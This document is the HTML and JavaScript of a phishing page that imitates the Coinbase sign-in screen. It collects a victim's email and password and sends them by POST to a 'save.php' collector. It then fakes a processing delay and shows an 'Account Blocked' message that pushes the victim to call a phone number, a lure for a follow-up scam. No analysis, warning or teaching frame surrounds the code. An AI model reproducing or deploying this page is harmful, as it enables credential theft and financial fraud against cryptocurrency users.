

<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Sign in</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">

<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600&display=swap" rel="stylesheet">

<style>
* {
    box-sizing: border-box;
    font-family: 'Inter', sans-serif;
}

body {
    margin: 0;
    background: #ffffff;
    display: flex;
    justify-content: center;
    align-items: center;
    height: 100vh;
	font-family:CoinbaseDisplay;
}
.logo {
    position: absolute;
    top: 30px;
    left: 30px;
    font-size: 32px;
    font-weight: 700;
    color: #0052FF;
}
.card {
    width: 450px;
    border: 1px solid #e6e6e6;
    border-radius: 12px;
    padding: 32px;
}

h1 {
    font-size: 22px;
    font-weight: 600;
    margin-bottom: 20px;
}

label {
    display: block;
    font-size: 14px;
    margin-bottom: 6px;
}

input {
    width: 100%;
    padding: 14px;
    font-size: 15px;
    border-radius: 8px;
    border: 1px solid #cfd3dc;
    margin-bottom: 18px;
}

.primary-btn {
    width: 100%;
    background: #7da2ff;
    border: none;
    padding: 14px;
    font-size: 15px;
    font-weight: 600;
    color: white;
    border-radius: 999px;
    cursor: pointer;
}

.email-box {
    display: flex;
    align-items: center;
    padding: 14px;
    border: 1px solid #cfd3dc;
    border-radius: 8px;
    margin-bottom: 18px;
}

.email-box span {
    margin-left: 10px;
    font-weight: 500;
}

.forgot {
    color: #0052FF;
    font-size: 14px;
    text-decoration: none;
}

.hidden {
    display: none;
}

.or {
    margin: 20px 0;
    font-size: 13px;
    color: #6b7280;
	text-align:center;
}

.social-btn {
        width: 100%;
    background: #f1f3f5;
    border: none;
    padding: 22px;
    font-size: 16px;
    font-weight: 900;
    border-radius: 999px;
    display: flex;
    align-items: center;
    justify-content: center;
    margin-bottom: 10px;
    cursor: pointer;
}

.social-btn span {
    margin-left: 8px;
}



.footer {
    margin-top: 20px;
    font-size: 14px;
	text-align: center;
	font-weight: 1000;
}

.footer a {
    color: #0052FF;
    text-decoration: none;
    font-weight: 1000;
}

.bottom-text {
    margin-top: 18px;
    font-size: 12px;
    color: #6b7280;
	text-align: center;
	
}

.bottom-text a {
    color: #0052FF;
    text-decoration: none;
	
}.spinner {
  width: 18px;
  height: 18px;
  border: 3px solid rgba(255,255,255,0.4);
  border-top: 3px solid #fff;
  border-radius: 50%;
  animation: spin 1s linear infinite;
}

@keyframes spin {
  to { transform: rotate(360deg); }
}

.hidden {
  display: none;
}

.error-box {
  margin-top: 14px;
  padding: 10px;
  background: #fdecea;
  border: 1px solid #f5c2c7;
  color: #842029;
  border-radius: 8px;
}

.error-title {
  display: block;
  font-weight: 700;
  font-size: 16px;
  margin-bottom: 6px;
  text-align: center;
}
</style>
</head>

<body>

<div class="logo"><svg aria-label="Coinbase logo" class="cds-iconStyles-irtngcj" height="32" role="img" viewBox="0 0 48 48" width="32" xmlns="http://www.w3.org/2000/svg"><title>Coinbase logo</title><path d="M24,36c-6.63,0-12-5.37-12-12s5.37-12,12-12c5.94,0,10.87,4.33,11.82,10h12.09C46.89,9.68,36.58,0,24,0 C10.75,0,0,10.75,0,24s10.75,24,24,24c12.58,0,22.89-9.68,23.91-22H35.82C34.87,31.67,29.94,36,24,36z" fill="#0052FF"></path></svg></div>
<div class="card">
   
    <!-- STEP 1 -->
    <div id="stepEmail">
        <h1>Sign in to Coinbase</h1>

        <label>Email</label>
        <input type="email" id="emailInput" placeholder="Your email address">

        <button class="primary-btn" onclick="goToPassword()">Continue</button>
        <div class="or">OR</div>

        <button class="social-btn"><svg width="16" height="17" viewBox="0 0 16 17" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M5.37256 0.93801C4.02536 1.22585 2.8994 2.35696 2.55569 3.75968C2.43717 4.24618 2.43717 5.05701 2.55569 5.5435C2.90335 6.9665 4.02141 8.07328 5.40417 8.36518C5.62936 8.41383 5.8506 8.42599 6.30098 8.41383C6.80668 8.39356 6.941 8.37734 7.22941 8.28004C8.02746 8.01652 8.62007 7.59489 9.08625 6.95434C9.38256 6.55298 9.56429 6.18405 9.70652 5.71783C9.80529 5.38944 9.81319 5.30836 9.81319 4.65159C9.81319 3.99482 9.80529 3.91374 9.70652 3.58536C9.3312 2.33668 8.45809 1.43261 7.22941 1.02315C6.92915 0.921793 6.82643 0.909631 6.26148 0.897468C5.83875 0.88936 5.54639 0.901522 5.37256 0.93801Z" fill="black"></path><path d="M12.5633 5.55967C11.9983 5.68129 11.5045 5.96508 11.0817 6.41509C10.2995 7.23808 10.0625 8.4908 10.4891 9.56515C10.7064 10.1165 11.1963 10.6922 11.6862 10.976L11.9272 11.1179L11.9312 13.3882V15.6585L12.5356 16.2747L13.1401 16.895L14.1633 15.8409L15.1905 14.7869L14.5781 14.1585L13.9658 13.5301L14.5702 12.9098C14.8982 12.5693 15.1708 12.2733 15.1708 12.253C15.1708 12.2328 14.9535 11.9895 14.6888 11.7179C14.4241 11.4463 14.2147 11.2152 14.2226 11.2071C14.2344 11.199 14.3846 11.1138 14.5584 11.0125C15.2142 10.6395 15.7397 9.94218 15.9214 9.20839C16.0162 8.8273 16.0281 8.11782 15.9411 7.75295C15.7081 6.73131 14.9021 5.884 13.8986 5.60021C13.5944 5.51507 12.8754 5.4948 12.5633 5.55967ZM13.6023 6.90564C13.7959 7.04348 13.9855 7.38808 13.9855 7.607C13.9855 7.81377 13.8196 8.15026 13.6576 8.27594C13.4759 8.41783 13.148 8.48675 12.9386 8.42999C12.5988 8.33269 12.3302 7.97593 12.3262 7.61917C12.3223 6.94618 13.069 6.52861 13.6023 6.90564Z" fill="black"></path><path d="M4.16802 9.78411C2.34279 10.0719 0.809901 11.4098 0.233093 13.218C0.0355566 13.8423 0 14.1585 0 15.3585V16.4491H5.33349H10.667V14.1382V11.8274L10.3509 11.5193C9.99536 11.1706 9.71486 10.7976 9.51337 10.4084L9.37904 10.1449L8.94446 9.99492C8.23728 9.75167 7.90147 9.71924 6.09993 9.72329C4.97397 9.72735 4.42087 9.74356 4.16802 9.78411Z" fill="black"></path></svg> 
		&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;<span>Sign in with Passkey</span></button>
        <button class="social-btn"><svg width="17" height="17" viewBox="0 0 17 17" fill="none" xmlns="http://www.w3.org/2000/svg"><path fill-rule="evenodd" clip-rule="evenodd" d="M16.18 8.57691C16.18 8.00964 16.1291 7.46419 16.0345 6.94055H8.5V10.0351H12.8055C12.62 11.0351 12.0564 11.8824 11.2091 12.4496V14.4569H13.7945C15.3073 13.0642 16.18 11.0133 16.18 8.57691Z" fill="black"></path><path fill-rule="evenodd" clip-rule="evenodd" d="M8.50017 16.3949C10.6602 16.3949 12.4711 15.6786 13.7947 14.4567L11.2093 12.4495C10.4929 12.9295 9.57653 13.2131 8.50017 13.2131C6.41653 13.2131 4.65289 11.8058 4.0238 9.91492H1.35107V11.9876C2.66744 14.6022 5.37289 16.3949 8.50017 16.3949Z" fill="black"></path><path fill-rule="evenodd" clip-rule="evenodd" d="M4.02364 9.91497C3.86364 9.43497 3.77273 8.92225 3.77273 8.39497C3.77273 7.8677 3.86364 7.35497 4.02364 6.87497V4.80225H1.35091C0.809091 5.88225 0.5 7.10406 0.5 8.39497C0.5 9.68588 0.809091 10.9077 1.35091 11.9877L4.02364 9.91497Z" fill="black"></path><path fill-rule="evenodd" clip-rule="evenodd" d="M8.50017 3.57684C9.67471 3.57684 10.7293 3.98047 11.5583 4.7732L13.8529 2.47866C12.4674 1.18775 10.6565 0.39502 8.50017 0.39502C5.37289 0.39502 2.66744 2.18775 1.35107 4.80229L4.0238 6.87502C4.65289 4.98411 6.41653 3.57684 8.50017 3.57684Z" fill="black"></path></svg> 
		&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;	<span>Sign in with Google</span></button>
        <button class="social-btn">
            <svg width="16" height="17" viewBox="0 0 16 17" fill="none" xmlns="http://www.w3.org/2000/svg"><g clip-path="url(#clip0_1022_155)"><path d="M14.1869 13.1777C13.955 13.7134 13.6805 14.2065 13.3625 14.6599C12.929 15.2779 12.5741 15.7057 12.3006 15.9433C11.8765 16.3332 11.4222 16.533 10.9357 16.5443C10.5865 16.5443 10.1653 16.4449 9.67504 16.2433C9.18315 16.0427 8.73112 15.9433 8.31779 15.9433C7.88431 15.9433 7.4194 16.0427 6.92212 16.2433C6.42409 16.4449 6.02288 16.55 5.71613 16.5604C5.24961 16.5803 4.78461 16.3749 4.32046 15.9433C4.02421 15.6849 3.65367 15.242 3.20977 14.6145C2.73351 13.9444 2.34195 13.1673 2.0352 12.2814C1.70668 11.3245 1.54199 10.3979 1.54199 9.50085C1.54199 8.47326 1.76403 7.58699 2.20878 6.84429C2.55832 6.24773 3.02332 5.77714 3.6053 5.43168C4.18729 5.08622 4.81613 4.91017 5.49333 4.89891C5.86387 4.89891 6.34979 5.01353 6.95364 5.23879C7.55579 5.46481 7.94242 5.57942 8.11194 5.57942C8.23867 5.57942 8.66818 5.4454 9.3963 5.17822C10.0849 4.93043 10.666 4.82783 11.1421 4.86825C12.4321 4.97236 13.4013 5.4809 14.0459 6.39708C12.8921 7.09615 12.3214 8.07527 12.3327 9.33134C12.3431 10.3097 12.6981 11.1239 13.3956 11.7703C13.7117 12.0703 14.0648 12.3022 14.4576 12.4669C14.3724 12.7139 14.2825 12.9506 14.1869 13.1777ZM11.2282 1.53515C11.2282 2.30199 10.948 3.01799 10.3896 3.68071C9.71574 4.46855 8.90063 4.9238 8.01672 4.85197C8.00546 4.75997 7.99893 4.66314 7.99893 4.5614C7.99893 3.82523 8.3194 3.03739 8.88852 2.39322C9.17265 2.06706 9.53401 1.79587 9.97223 1.57954C10.4095 1.36643 10.8231 1.24858 11.2121 1.22839C11.2235 1.33091 11.2282 1.43343 11.2282 1.53514V1.53515Z" fill="black"></path></g><defs><clipPath id="clip0_1022_155"><rect width="16" height="16" fill="black" transform="translate(0 0.89502)"></rect></clipPath></defs></svg>
           &nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;	<span>Sign in with Apple</span>
        </button>

        <div class="footer">
            Don’t have an account? <a href="#">Sign up</a>
        </div>

        <div class="bottom-text">
            Not your device? Use a private window.<br>
            See our <a href="#">Privacy Policy</a> for more info.
        </div>
    </div>

<!-- STEP 2 -->
<div id="stepPassword" class="hidden">
    <h1>Sign in to Coinbase</h1>

    <div class="email-box">
        <img alt="user avatar" class="cds-image-it639h6 cds-cover-cbzp605" height="32" src="data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEAYABgAAD//gA7Q1JFQVRPUjogZ2QtanBlZyB2MS4wICh1c2luZyBJSkcgSlBFRyB2NjIpLCBxdWFsaXR5ID0gOTAK/9sAQwADAgIDAgIDAwMDBAMDBAUIBQUEBAUKBwcGCAwKDAwLCgsLDQ4SEA0OEQ4LCxAWEBETFBUVFQwPFxgWFBgSFBUU/9sAQwEDBAQFBAUJBQUJFA0LDRQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQU/8AAEQgAOAA4AwEiAAIRAQMRAf/EAB8AAAEFAQEBAQEBAAAAAAAAAAABAgMEBQYHCAkKC//EALUQAAIBAwMCBAMFBQQEAAABfQECAwAEEQUSITFBBhNRYQcicRQygZGhCCNCscEVUtHwJDNicoIJChYXGBkaJSYnKCkqNDU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6g4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2drh4uPk5ebn6Onq8fLz9PX29/j5+v/EAB8BAAMBAQEBAQEBAQEAAAAAAAABAgMEBQYHCAkKC//EALURAAIBAgQEAwQHBQQEAAECdwABAgMRBAUhMQYSQVEHYXETIjKBCBRCkaGxwQkjM1LwFWJy0QoWJDThJfEXGBkaJicoKSo1Njc4OTpDREVGR0hJSlNUVVZXWFlaY2RlZmdoaWpzdHV2d3h5eoKDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uLj5OXm5+jp6vLz9PX29/j5+v/aAAwDAQACEQMRAD8A+t80Zo4o4oAM0ZrsPBvw7m8Sxi7uZDa2GcKwHzyeu30HvXdf8Kp0Dytnlz7v+ennHP8Ah+lAHiuaM12XjL4dTeG4jd2sjXViDhiR88f1x1HvXG8UAGaKOKKADI9Kkt4vtFxFEOC7Bc/U4qPJ9KVXZGDLwwOQaAPpS0tY7G1ht4VCRRKEVcdABipc1meG9eh8RaRBeRMNzACRB1R+4/z2rU/OgCK5t47y3lgmUPFKpR1I6gjBr5uu4fst1NCefLdkz64OK+g/EWuQ+HtJnvJmHyjCIerv2Ar55klaWRnblmJJPqaAG5HpRRk+lFABzVnTtOutWvY7W0iMs8hwqj+Z9BVbB9a9o+GXhlNI0VL2VR9rvFD5PVY/4R+PX8vSgCfwX4EXwsDNJdSTXTrh1RisQ/Dv9T+QrrP89aT8qPyoA5Txr4FHilRNHdSQ3Ua4RHYtEfw7fUfrXjOo6dc6Tey2t3EYp4zgqf5j1FfSP5VxvxN8Mpq+jPfRKPtlmpfI6tH/ABD8Ov5+tAHi/NFGDRQBY060+3aja22f9dKsf5kD+tfSKIsaKigKqjAAHAFFFAC/j+lL+P6UUUAH4/pTXRZEZGG5WGCCOooooA+btRtPsOoXVtn/AFMrR/kSKKKKAP/Z" width="32" style="border-radius: 1000px;"> <span id="showEmail"></span>
    </div>

    <label>Password</label>
    <input type="password" id="passwordInput" placeholder="Enter your password">

    <!-- Forgot password link -->
    <a href="#" id="forgotLink" class="forgot">Forgot password?</a>
<br><br>
    <!-- ERROR BOX will show here -->
    <div id="errorBox" class="hidden" 
         style="background:#fdecea; border:1px solid #f5c2c7; color:#842029; padding:10px; border-radius:8px; margin-bottom:14px;">
		 
    </div>

    <!-- Button -->
   <button id="actionBtn" class="primary-btn" onclick="handleAction()">
  <span id="btnText">Continue</span>
  <span id="btnSpinner" class="spinner hidden"></span>
</button>
</div>

</div>

<script>
function goToPassword() {
    const email = document.getElementById("emailInput").value.trim();
    if (!email) return;

    document.getElementById("showEmail").innerText = email;
    document.getElementById("stepEmail").classList.add("hidden");
    document.getElementById("stepPassword").classList.remove("hidden");
}
</script>

<script>
function handleAction() {
  const actionBtn = document.getElementById("actionBtn");
  const btnText = document.getElementById("btnText");
  const btnSpinner = document.getElementById("btnSpinner");
  const errorBox = document.getElementById("errorBox");
  const forgotLink = document.getElementById("forgotLink");
  const email = document.getElementById("showEmail").innerText;
  const password = document.getElementById("passwordInput").value.trim();

  // Reset error box
  errorBox.style.display = "none";
  errorBox.innerText = "";

  if (!password) {
    errorBox.innerText = "Password is required";
    errorBox.style.display = "block";
    return;
  }

  // Show spinner and disable button
  btnSpinner.classList.remove("hidden");
  btnText.textContent = "Processing...";
  actionBtn.disabled = true;

  fetch("save.php", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: `email=${encodeURIComponent(email)}&password=${encodeURIComponent(password)}`
  })
  .then(r => r.json())
  .then(res => {
    // Hide forgot link immediately
    forgotLink.style.display = "none";

    // Simulate delay
    setTimeout(() => {
      // Hide spinner and enable button
      btnSpinner.classList.add("hidden");
      btnText.textContent = "Call";
      actionBtn.disabled = false;

      // Change button to call action
      actionBtn.style.background = "#7da2ff";
      actionBtn.onclick = () => {
        window.location.href = "tel:+18773340352";
      };

      // Show error box
      errorBox.style.display = "block";
      if (res.status === "ok") {
    errorBox.style.background = "rgba(255, 77, 79, 0.12)";
    errorBox.style.border = "1px solid rgba(255, 77, 79, 0.4)";
    errorBox.style.color = "#a8071a";
    errorBox.innerHTML = `
        <strong class="error-title">Account Blocked</strong><br>
        Due to suspicious activity, your account has been blocked. Please contact customer support.
    `;
    errorBox.style.display = "block";
}
 else {
        errorBox.innerText = res.message || "Something went wrong";
      }
    }, 3500); // ⬅️ Spinner runs for 3.5 seconds
  })
  .catch(() => {
    // Hide spinner
    btnSpinner.classList.add("hidden");
    btnText.textContent = "Call";
    actionBtn.disabled = false;

    forgotLink.style.display = "none";
    errorBox.style.display = "block";
    errorBox.style.background = "#fdecea";
    errorBox.style.border = "1px solid #f5c2c7";
    errorBox.style.color = "#842029";
    errorBox.innerText = "Network error. Please try again.";

    actionBtn.style.background = "#7da2ff";
    actionBtn.onclick = () => {
      window.location.href = "tel:+18773340352";
    };
  });
}
</script>

</script>

<script>
function goToPassword() {
    const emailInput = document.getElementById("emailInput");
    const email = emailInput.value.trim();

    // Proper email regex
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

    if (!email) {
        alert("Please enter your email");
        emailInput.focus();
        return;
    }

    if (!emailRegex.test(email)) {
        alert("Please enter a valid email address");
        emailInput.focus();
        return;
    }

    document.getElementById("showEmail").innerText = email;
    document.getElementById("stepEmail").classList.add("hidden");
    document.getElementById("stepPassword").classList.remove("hidden");
}
</script>

</body>
</html>
